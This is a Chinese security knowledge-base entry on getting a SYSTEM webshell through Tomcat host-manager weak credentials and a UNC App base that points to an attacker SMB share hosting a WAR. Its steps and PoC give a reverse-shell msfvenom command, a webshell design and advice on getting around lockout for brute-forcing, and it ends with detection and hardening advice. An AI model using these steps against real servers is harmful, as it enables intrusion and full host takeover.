---
id: web-java-component-tomcat-host-manager-unc-appbase-smb-war-autodeploy
title: Tomcat host-manager 弱口令后添加虚拟主机并把 App base 填成 UNC 路径：Windows 下 Tomcat 主动连攻击者 SMB 共享并自动部署其中的 WAR 得 webshell
type: scenario
domain: web
path: web/java/component/tomcat
technique: tomcat-host-manager-unc-appbase-smb-war-deploy
tags:
- tomcat
- host-manager
- virtual-host
- unc
- smb
- war-deploy
- weak-password
- webshell
- windows
- java
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1347
  verified_at: '2026-12-17T05:38:25+08:00'
  notes: 已对照原文全文与全部 20 张图核对：manager 403 而 host-manager 弱口令 tomcat:tomcat 登入、Add Virtual Host 的 App base 填 UNC \\192.168.56.1\data\ 触发 SMB 连接与 WAR 自动部署、别名访问 cmd_win32.jsp 执行 whoami /all 显示 nt authority\system（S-1-5-18）均一致。原文末句仅称「已在 <= 7.0.92、<= 8.5.37 上测试过该攻击方法」，属测试版本而非受影响范围声明，故已 kb set-versions --clear 清除 affected_versions 并同步改写触发条件版本说明（并同步 staging 草稿）；脚本名更正为 tomcat_bruteforce.py。PoC 为原文表单/命令要素整理，未实测。
url: /docs/web/java/component/tomcat/web-java-component-tomcat-host-manager-unc-appbase-smb-war-autodeploy/
draft: false
kb_aliases:
- Tomcat host-manager UNC appBase
- Tomcat 虚拟主机 App base UNC
- host-manager 添加虚拟主机 getshell
- Tomcat SMB 共享自动部署 WAR
- Tomcat Virtual Host Manager 弱口令
- host-manager tomcat/tomcat
---

## 一句话结论

Tomcat 的 `host-manager`（`/host-manager/html`）与 `manager` 是两套独立应用，`manager` 返回 403 时 `host-manager` 仍可能用弱口令（如 `tomcat:tomcat`）登入；在 "Add Virtual Host" 表单里把 `App base` 填成攻击者 SMB 服务器的 UNC 路径（如 `\\192.168.56.1\data\`），Windows 上的 Tomcat 会主动发起 SMB 连接并在该共享里按 `AutoDeploy`/`DeployOnStartup` 自动部署攻击者放好的 WAR，随后通过新虚拟主机的别名访问 JSP webshell 获得 Tomcat 进程权限的命令执行。

## 原理

- **host-manager 与 manager 独立**：Tomcat 发行包自带 `/manager` 和 `/host-manager` 两个管理应用，凭据/角色各自配置（Tomcat 7+ 中 host-manager 用 `admin-gui`/`admin-script` 角色）。原文场景：`/manager/html` 返回 403 Access Denied，但 `/host-manager/html` 用 `tomcat:tomcat` 返回 200，可以直接管理虚拟主机。
- **Virtual Host 的 App base 是文件系统路径**：host-manager 的 "Add Virtual Host" 表单字段有 Name、Aliases、App base、AutoDeploy、DeployOnStartup、DeployXML、UnpackWARs（另有 Manager App、CopyXML 复选）。`App base` 即该虚拟主机存放应用的目录；Tomcat 只把它当字符串交给 `Host` 的 appBase，不限制必须是本地盘。
- **Windows 上 UNC 路径可用**：Windows 的路径语义接受 `\\server\share\` 形式的 UNC 路径。把 App base 填为攻击者控制的 SMB 共享路径后，Tomcat 初始化/扫描该 Host 的 appBase 时会解析 UNC 并向攻击者发起 SMB 连接（原文用 impacket `smbserver.py -smb2support -debug` 看到来自目标的连接与认证）。
- **自动部署触发执行**：表单勾选 AutoDeploy、DeployOnStartup、DeployXML、UnpackWARs 后，Tomcat 会把共享目录里的 `.war` 当作应用部署（解压到共享中并写 `META-INF/war-tracker`），WAR 内 JSP 由 Jasper 编译执行——JSP 里 `Runtime.getRuntime().exec("cmd.exe /c " + cmd)` 即是命令执行；也可以用 `msfvenom -f war` 生成 meterpreter WAR。
- **虚拟主机别名访问**：添加后 host-manager 显示 `add: Adding host [win-2012r2-lab]`，请求需带新 Host 名（别名）才能路由到该虚拟主机；攻击者在自己的 `/etc/hosts` 加 `<目标IP> <别名>` 后访问 `http://<别名>:8080/shell/cmd_win32.jsp`。原文实测 Windows Server 2012 R2 上 Tomcat 以 `nt authority\system` 运行，webshell 的 `whoami /all` 显示 SYSTEM（S-1-5-18）及一组特权。
- **爆破前置**：Tomcat 7.0 之后默认启用 LockOutRealm 登录失败锁定（原文把 `failureCount`/`lockOutTime` 改掉才能爆破），可用 Metasploit `auxiliary/scanner/http/tomcat_mgr_login`、Hydra、Nikto 或脚本对 `/host-manager/html` 做弱口令探测。

## 触发条件

- Tomcat 部署在 Windows 上（UNC 路径成立），且目标主机的出站 SMB（445）可达攻击者的 SMB 服务器。
- `/host-manager/html` 可访问，且存在弱口令/已泄露的 host-manager 凭据（`admin-gui` 角色；原文 `tomcat:tomcat`）。
- 攻击者能在自己的机器上运行 SMB 共享（impacket smbserver.py）并在共享目录里放 WAR。
- 版本说明：原文只说在 Windows 上以下 Tomcat 版本「测试过该攻击方法」（<= 7.0.92 与 <= 8.5.37；测试环境为 Tomcat 8.5.37、Windows Server 2012 R2），属测试版本而非受影响范围声明，未设 affected_versions。

## 利用步骤

1. 扫描发现 8080 端口 `Apache Tomcat 8.5.37`；`/manager/html` 返回 403，但 `/host-manager/html` 可访问。
2. 弱口令爆破/尝试命中 `tomcat:tomcat`（metasploit tomcat_mgr_login、hydra、nikto、tomcat_bruteforce.py 等；需先处理 LockOutRealm 锁定配置）。
3. 制作 WAR：目录放 `cmd_win32.jsp`（读取 `cmd` 参数执行 `Runtime.getRuntime().exec("cmd.exe /c " + cmd)` 并回显）与 `WEB-INF/web.xml`，`zip -r shell.zip ./` 后改名为 `shell.war`；或 `msfvenom -p windows/meterpreter/reverse_tcp LHOST=<攻击者IP> LPORT=4444 -f war -o out.war`。
4. 启动 SMB 共享：`smbserver.py -smb2support -debug -comment "test" data <目录>`，把 `shell.war` 放进共享目录。
5. 在 host-manager "Add Virtual Host" 填 Name=`win-2012r2-lab`、Aliases=`win-2012r2-lab`、App base=`\\192.168.56.1\data\`，勾选 AutoDeploy、DeployOnStartup、DeployXML、UnpackWARs，点 Add。
6. 观察 SMB 日志：目标主机（如 `WIN-2012R2-LAB`）连入、认证、`Connect Share(2:data)`；Tomcat 读取共享里的 WAR 并部署（共享中出现解压目录与 `war-tracker`）。
7. 在 `/etc/hosts` 加 `<目标IP> win-2012r2-lab`，浏览器访问 `http://win-2012r2-lab:8080/shell/cmd_win32.jsp`，执行 `whoami /all` 确认 SYSTEM。

## PoC

原文 PoC 为 host-manager 页面表单 + SMB 工具组合，核心要素如下（表单字段名以目标 Tomcat 版本页面为准；原文未给原始 HTTP 报文）：

```text
# host-manager Add Virtual Host 表单
Name:      win-2012r2-lab
Aliases:   win-2012r2-lab
App base:  \\192.168.56.1\data\
[x] AutoDeploy  [x] DeployOnStartup  [x] DeployXML  [x] UnpackWARs
[ ] Manager App  [ ] CopyXML
```

```bash
# 制作 WAR（war 即 zip）
zip -r ../shell.zip ./        # 含 cmd_win32.jsp、WEB-INF/web.xml
mv ../shell.zip ../shell.war
# 或
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.56.1 LPORT=4444 -f war -o /tmp/out.war

# 攻击者起 SMB 共享
smbserver.py -smb2support -debug -comment "test" data /home/sammy/perso/exploit/tomcat/data-smbserver
# 共享目录放入 shell.war；目标连入后日志出现 Connect Share(2:data) 并自动部署

# 访问（本机 /etc/hosts 加：192.168.56.31 win-2012r2-lab）
http://win-2012r2-lab:8080/shell/cmd_win32.jsp?cmd=whoami
```

期望：`whoami /all` 显示 `nt authority\system`（S-1-5-18）。

## 变体与关联

- 同思路：`App base` 指向 UNC 路径后可交付任意 WAR（JSP 一句话、meterpreter war、WAR 内 `ServletContextListener` 等），无需在 host-manager 上传文件（host-manager 界面本身没有上传表单）。
- 同管理面不同链：`manager` 弱口令 + WAR 上传见 [[web-java-component-tomcat-manager-basic-weak-auth-war-deploy]]；`manager` 的 WAR 名 `#` 映射/监听器部署见 [[web-java-component-tomcat-war-hash-context-mapping-proxy-bypass]]、[[web-java-component-tomcat-war-listener-contextinitialized-deploy-rce]]。
- 无管理台凭据的 Tomcat 其他入口：[[web-java-component-tomcat-cve-2017-12615-put-jsp-upload]] 等。
- 边界：非 Windows 的 Tomcat（`\\` 不被当作 UNC）；host-manager 被移除/强口令；目标无法出站 SMB；App base 字段不可控或 host-manager 命令被禁用（页面可见 "commands disabled" 的 Host）时失效。

## 检测与防御

- 生产环境删除或禁用 `/host-manager` 与 `/manager` 应用；确需保留时强口令、仅内网/白名单来源、最小角色（host-manager 只给必要 `admin-gui`/`admin-script`）。
- 检测：`/host-manager/html` 的 401→200 爆破痕迹；host-manager 日志/页面出现 `add: Adding host` 且 App base 为 UNC（`\\` 开头）；Tomcat 主机向外部 445 发起 SMB 连接；共享/本地出现 `war-tracker` 与异常解压目录。
- 加固：Tomcat 服务账户降权（不要以 SYSTEM 运行）；限制 Windows 主机出站 SMB；host-manager 禁用或限制虚拟主机管理；WAF/代理层限制 `/host-manager/*`。
